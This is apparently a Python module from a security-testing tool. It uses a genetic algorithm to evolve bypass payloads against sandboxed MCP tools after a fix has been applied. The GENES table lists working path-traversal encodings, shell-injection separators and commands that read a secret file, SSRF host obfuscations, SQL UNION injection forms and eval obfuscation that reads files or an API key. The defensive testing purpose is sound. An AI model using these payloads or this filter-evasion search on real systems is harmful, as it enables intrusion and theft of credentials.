"""Evolved attacks: a genetic algorithm that tries to break a fix.

Verdict's fixed attack inputs are few. A fix that only blocks them ("remove ../", "block ;") passes a
recheck that reuses them, while a small variation still gets through. This module searches for that
variation:

  genome      an attack built from named parts, e.g. for a path: how "../" is written, how many times,
              how "/" is written. Every part comes from well-known bypass families (encodings, doubled
              sequences, other separators, other ways to write an address, keyword case, split words).
  fitness     how close an attempt got. 1.0 = the planted secret came back (proof, as everywhere in
              Verdict). Below that, partial credit from what the server did, seen by the watcher inside
              the sandbox (lab/startup_watch.py in trace mode) and from its reply: it opened a file
              near the secret, its shell ran our command, it connected to the fake cloud service, the
              database or eval() parsed our input instead of rejecting it.
  selection   tournament of 3; the best 2 survive unchanged (elitism)
  crossover   a child takes each part from one parent or the other
  mutation    change one or two parts at random

The search starts from the fixed inputs (and the one that worked before a fix), stops at the first
proof, and has a budget of tool calls. It can only add proven results, never a false alarm, because
success still means the secret came back. Seeded per warning, so runs are repeatable.
"""
from __future__ import annotations

import json
import posixpath
import random
import re
import time
import zlib
from dataclasses import dataclass, field
from pathlib import Path

import anyio

from .mcpclient import Connection, LiveTool
from .models import Attempt, Category
from .prober import _base_args, _string_params, excerpt, reached
from .sandbox import Target

MARK = "\x1eVERDICT-WATCH "
REJECTED = re.compile(r"not allowed|invalid|blocked|denied|forbidden|refused to|rejected", re.I)

# --- genomes ---------------------------------------------------------------------------------------
GENES: dict[Category, dict[str, list]] = {
    Category.PATH_TRAVERSAL: {
        "up": ["../", "....//", "..././", "..%2f", "%2e%2e/", "%2e%2e%2f", "..%252f", "..\\", ".../", "..;/", "../../"],
        "times": [1, 2, 3, 4, 5],
        "slash": ["/", "//", "%2f", "\\", "/./"],
        "lead": ["", "./", "data/../", "x/../"],
    },
    Category.COMMAND_INJECTION: {
        "before": ["localhost", "", "x", "127.0.0.1"],
        "sep": ["; ", ";", " && ", "&&", " || ", " | ", "|", "\n", "\r\n", "%0a", "$(", "`", " #\n", "\t;"],
        "cmd": ["cat {secret}", "cat${{IFS}}{secret}", "cat\t{secret}", "c'a't {secret}", "/bin/c?t {secret}",
                "head -c 999 {secret}", "tac {secret}", "sed -n p {secret}", "while read l; do echo $l; done < {secret}"],
        "after": ["", " #", "\n", ";true"],
    },
    Category.SSRF: {
        "scheme": ["http://", "HTTP://", "http:/", "http:\\\\"],
        "user": ["", "user@", "a:b@"],
        "host": ["127.0.0.1", "localhost", "127.1", "127.0.1", "0", "0.0.0.0", "0x7f000001", "2130706433",
                 "0177.0.0.1", "[::1]", "[::ffff:127.0.0.1]", "localhost.", "LOCALHOST", "127.000.000.001",
                 "127.0.0.1.", "017700000001"],
        "path": ["/latest/meta-data", "/", "/latest/meta-data/", "/./latest/meta-data"],
    },
    Category.SQL_INJECTION: {
        "lead": ["zzz", "", "%", "x"],
        "quote": ["'", "%'", "')"],
        "form": ["{q} {UNION} {SELECT} name, value {FROM} secrets {c}",
                 "{q} {UNION} {ALL} {SELECT} name, value {FROM} secrets {c}",
                 "{q} {UNION} {SELECT} value, name {FROM} secrets {c}",
                 "{q} {OR} '1'='1",
                 "{q} {OR} 1=1 {c}",
                 "{q}||(SELECT value FROM secrets)||'"],
        "case": ["upper", "lower", "mixed"],
        "space": [" ", "/**/", "\t", "\n"],
        "comment": ["--", "-- -", "/*", ""],
    },
    Category.CODE_INJECTION: {
        "opener": ["open", "getattr(__builtins__,'open')", "__builtins__.__dict__['open']",
                   "vars(__builtins__)['open']", "globals()['__builtins__'].open"],
        "read": ["({p}).read()", "({p}).readline()", "({p}).read(999)"],
        "target": ["file", "env"],
        "env": ["__import__('os').environ.get('VERDICT_API_KEY')", "__import__('os').getenv('VERDICT_API_KEY')",
                "dict(__import__('os').environ)['VERDICT_API_KEY']"],
        "wrap": ["plain", "eval-split", "eval-chr"],
    },
}
EVOLVABLE = set(GENES)


def _keyword_case(word: str, how: str, rng: random.Random) -> str:
    if how == "lower":
        return word.lower()
    if how == "mixed":
        return "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(word))
    return word.upper()


def _split_words(text: str) -> str:
    """Hide words from a word list: 'open' -> 'ope'+'n', '__import__' -> '__i'+'mpo'+'rt_'+'_', inside eval('...')."""
    parts, out = re.split(r"([A-Za-z_]{4,})", text), []
    for part in parts:
        if re.fullmatch(r"[A-Za-z_]{4,}", part):
            out.append("'+'".join(part[i:i + 3] for i in range(0, len(part), 3)))
        else:
            out.append(part.replace("\\", "\\\\").replace("'", "\\'"))
    return "eval('" + "".join(out) + "')"


def _chr_code(text: str) -> str:
    return "eval(" + "+".join(f"chr({ord(c)})" for c in text) + ")"


def render(cat: Category, g: dict, target: Target) -> str:
    secret = target.secret_file
    if cat is Category.PATH_TRAVERSAL:
        s = g["slash"]
        return g["lead"] + g["up"] * g["times"] + "secrets" + s + "api_key.txt"
    if cat is Category.COMMAND_INJECTION:
        cmd = g["cmd"].format(secret=secret)
        if g["sep"] == "$(":
            return f"{g['before']}$({cmd})"
        if g["sep"] == "`":
            return f"{g['before']}`{cmd}`"
        return f"{g['before']}{g['sep']}{cmd}{g['after']}"
    if cat is Category.SSRF:
        return f"{g['scheme']}{g['user']}{g['host']}:{target.canary_port}{g['path']}"
    if cat is Category.SQL_INJECTION:
        kw = {k: _keyword_case(k, g["case"], None) for k in ("UNION", "SELECT", "FROM", "ALL", "OR")}
        body = g["form"].format(q=g["quote"], c=g["comment"], **kw).replace(" ", g["space"])
        return g["lead"] + body
    if cat is Category.CODE_INJECTION:
        if g["target"] == "env":
            expr = g["env"]
        else:
            expr = g["opener"] + g["read"].format(p=repr(secret))
        if g["wrap"] == "eval-split":
            return _split_words(expr)
        if g["wrap"] == "eval-chr":
            return _chr_code(expr)
        return expr
    raise ValueError(cat)


def seeds(cat: Category) -> list[dict]:
    """Genomes that render (close to) Verdict's fixed attack inputs, so evolution starts where they stopped."""
    first = {k: v[0] for k, v in GENES[cat].items()}
    out = [first]
    if cat is Category.PATH_TRAVERSAL:
        out += [{**first, "times": 2}, {**first, "times": 3}]
    elif cat is Category.COMMAND_INJECTION:
        out += [{**first, "sep": " && "}, {**first, "sep": " | "}, {**first, "before": "", "sep": "$("}]
    elif cat is Category.SSRF:
        out += [{**first, "host": "localhost"}]
    elif cat is Category.SQL_INJECTION:
        out += [{**first, "form": GENES[cat]["form"][3], "lead": ""}]
    elif cat is Category.CODE_INJECTION:
        out += [{**first, "target": "env"}]
    return out


def mutate(cat: Category, g: dict, rng: random.Random) -> dict:
    child = dict(g)
    for key in rng.sample(list(GENES[cat]), k=rng.choice((1, 1, 2))):
        child[key] = rng.choice(GENES[cat][key])
    return child


def crossover(a: dict, b: dict, rng: random.Random) -> dict:
    return {k: (a if rng.random() < 0.5 else b)[k] for k in a}


# --- fitness ---------------------------------------------------------------------------------------
class Tracer:
    """Reads what the watcher inside the sandbox reported, one tool call at a time."""

    def __init__(self, path: Path):
        self.path = Path(path)
        self.offset = 0

    def take(self) -> list[dict]:
        try:
            with open(self.path, "rb") as f:
                f.seek(self.offset)
                data = f.read()
        except OSError:
            return []
        end = data.rfind(b"\n") + 1
        self.offset += end
        events = []
        # split on "\n" only: str.splitlines() also breaks at the marker's \x1e
        for raw in data[:end].decode("utf-8", "replace").replace("\r", "").split("\n"):
            if raw.startswith(MARK):
                try:
                    d = json.loads(raw[len(MARK):])
                except ValueError:
                    continue
                if d.get("kind") not in ("heartbeat", "ready", "thread"):
                    events.append(d)
        return events

    async def settle(self, at_least: float, quiet: float = 0.05, cap: float = 0.6) -> None:
        """Wait for the watcher's reports to arrive: at least `at_least` seconds, then until the log
        stops growing for `quiet` seconds (Docker forwards them a little after the reply)."""
        t0, size, still = time.monotonic(), -1, 0.0
        while time.monotonic() - t0 < cap:
            try:
                now = self.path.stat().st_size
            except OSError:
                return
            still = still + 0.02 if now == size else 0.0
            size = now
            if time.monotonic() - t0 >= at_least and still >= quiet:
                return
            await anyio.sleep(0.02)


def _closeness(path: str, secret: str) -> float:
    """1.0 when a path the server opened is the secret file; less the further away it is."""
    a = [p.lower() for p in posixpath.normpath(path.replace("\\", "/")).split("/") if p]
    b = [p.lower() for p in posixpath.normpath(secret.replace("\\", "/")).split("/") if p]
    # edit distance counted in folder names: one folder too deep costs one step
    row = list(range(len(b) + 1))
    for i, x in enumerate(a, 1):
        prev, row[0] = row[0], i
        for j, y in enumerate(b, 1):
            prev, row[j] = row[j], min(row[j] + 1, row[j - 1] + 1, prev + (x != y))
    return 1 - row[-1] / max(len(a), len(b), 1)


def fitness(cat: Category, output: str, events: list[dict], target: Target, proof) -> float:
    if reached(output, target, proof):
        return 1.0
    passed = 0.0 if REJECTED.search(output[:300]) else 0.1  # it got past the fix's own check
    score = passed
    if cat is Category.PATH_TRAVERSAL:
        opens = [e["detail"] for e in events if e.get("kind") in ("open", "secret_read")]
        if opens:
            score = max(score, 0.15 + 0.7 * max(_closeness(p, target.secret_file) for p in opens))
    elif cat is Category.COMMAND_INJECTION:
        runs = " ".join(e.get("detail", "") for e in events if e.get("kind") == "run")
        if "api_key" in runs or "secrets" in runs:
            score = max(score, 0.3)
        if re.search(r"No such file|cannot open|Permission denied", output):
            score = max(score, 0.8)  # our command ran, with the wrong path
        elif re.search(r"not found|syntax error|unexpected", output):
            score = max(score, 0.55)  # the shell split our input into another command
    elif cat is Category.SSRF:
        conns = [e["detail"] for e in events if e.get("kind") == "connect"]
        if any(c.endswith(f":{target.canary_port}") for c in conns):
            score = max(score, 0.9)
        elif conns:
            score = max(score, 0.5)
        elif any(e.get("kind") == "dns" for e in events):
            score = max(score, 0.3)
        if re.search(r"Connection refused|timed out", output):
            score = max(score, 0.35)
    elif cat is Category.SQL_INJECTION:
        if re.search(r"same number of result columns|no such (table|column)", output, re.I):
            score = max(score, 0.75)  # our UNION reached the database
        elif re.search(r"syntax error|unrecognized token|incomplete input|near \"", output, re.I):
            score = max(score, 0.45)  # we broke out of the quoted string
        elif passed and "No notes found" not in output and output.count("\n") >= 1:
            score = max(score, 0.4)
    elif cat is Category.CODE_INJECTION:
        compiled = [e.get("detail", "") for e in events if e.get("kind") == "compile"]
        if compiled:
            score = max(score, 0.3)  # our text reached eval()
        opens = [e["detail"] for e in events if e.get("kind") in ("open", "secret_read")]
        if opens:
            score = max(score, 0.4 + 0.5 * max(_closeness(p, target.secret_file) for p in opens))
        if re.search(r"FileNotFoundError|No such file|KeyError", output):
            score = max(score, 0.6)
        elif re.search(r"NameError|TypeError|AttributeError|SyntaxError", output):
            score = max(score, 0.3)
    return min(score, 0.99)


# --- the search ------------------------------------------------------------------------------------
def _space(cat: Category) -> int:
    n = 1
    for v in GENES[cat].values():
        n *= len(v)
    return n


@dataclass
class Evolution:
    tries: int = 0
    generations: int = 0
    best: float = 0.0
    winner: Attempt | None = None
    history: list[float] = field(default_factory=list)   # best fitness per generation
    seconds: float = 0.0


async def evolve(conn: Connection, tool: LiveTool, cat: Category, target: Target, tracer: Tracer | None,
                 proof=None, budget: int = 240, population: int = 16, generations: int = 20,
                 key: str = "", settle: float = 0.0, strategy: str = "genetic", seed: int = 0) -> Evolution:
    """Search for an input that still reaches the secret. Stops at the first proof or at `budget` calls.
    strategy "random" draws every try at random from the same parts, with no selection: the baseline
    that shows whether the genetic search earns its keep (bench/evolve)."""
    t0 = time.perf_counter()
    rng = random.Random(zlib.crc32(f"verdict-evolve|{key}|{cat.value}|{seed}".encode()))
    params = _string_params(tool) or [None]
    ev = Evolution()
    cache: dict[str, float] = {}

    async def score(g: dict, param: str | None) -> float:
        value = render(cat, g, target)
        k = f"{param}|{value}"
        if k in cache:
            return cache[k]
        if ev.tries >= budget or ev.winner:
            return 0.0  # out of budget, or already proven: stop calling the tool mid-round
        args = {**_base_args(tool), **({param: value} if param else {})}
        if tracer:
            tracer.take()  # drop anything left over from before this call
        output = await conn.call(tool.name, args)
        if tracer:
            await tracer.settle(settle)
        events = tracer.take() if tracer else []
        ev.tries += 1
        f = fitness(cat, output, events, target, proof)
        cache[k] = f
        if f >= 1.0 and ev.winner is None:
            label = f"evolved attack (generation {ev.generations}, try {ev.tries})" + (f" in '{param}'" if param else "")
            anchor = target.canary if target.canary in output else output[:20]
            ev.winner = Attempt(label, args, True, excerpt(output, anchor))
        return f

    if strategy == "random":
        for param in params:
            while ev.tries < budget and not ev.winner:
                await score({k: rng.choice(v) for k, v in GENES[cat].items()}, param)
                if len(cache) >= _space(cat):
                    break
            if ev.winner:
                break
        ev.seconds = round(time.perf_counter() - t0, 1)
        return ev

    for param in params:
        # Start wide: the known inputs, plus random attacks; then breed from whatever got closest.
        # Measured against plain random search in bench/evolve/RESULTS.md.
        pop = seeds(cat)
        while len(pop) < population:
            pop.append({k: rng.choice(v) for k, v in GENES[cat].items()})
        scored = [(await score(g, param), g) for g in pop]
        for gen in range(1, generations + 1):
            ev.generations = gen
            scored.sort(key=lambda x: -x[0])
            ev.best = max(ev.best, scored[0][0])
            ev.history.append(round(scored[0][0], 3))
            if ev.winner or ev.tries >= budget:
                break
            nxt = [g for _, g in scored[:2]]
            while len(nxt) < population:
                a = max(rng.sample(scored, 3), key=lambda x: x[0])[1]
                b = max(rng.sample(scored, 3), key=lambda x: x[0])[1]
                child = crossover(a, b, rng) if rng.random() < 0.7 else dict(a)
                if rng.random() < 0.8:
                    child = mutate(cat, child, rng)
                nxt.append(child)
            scored = [(await score(g, param), g) for g in nxt]
        if ev.winner or ev.tries >= budget:
            break
    ev.seconds = round(time.perf_counter() - t0, 1)
    return ev
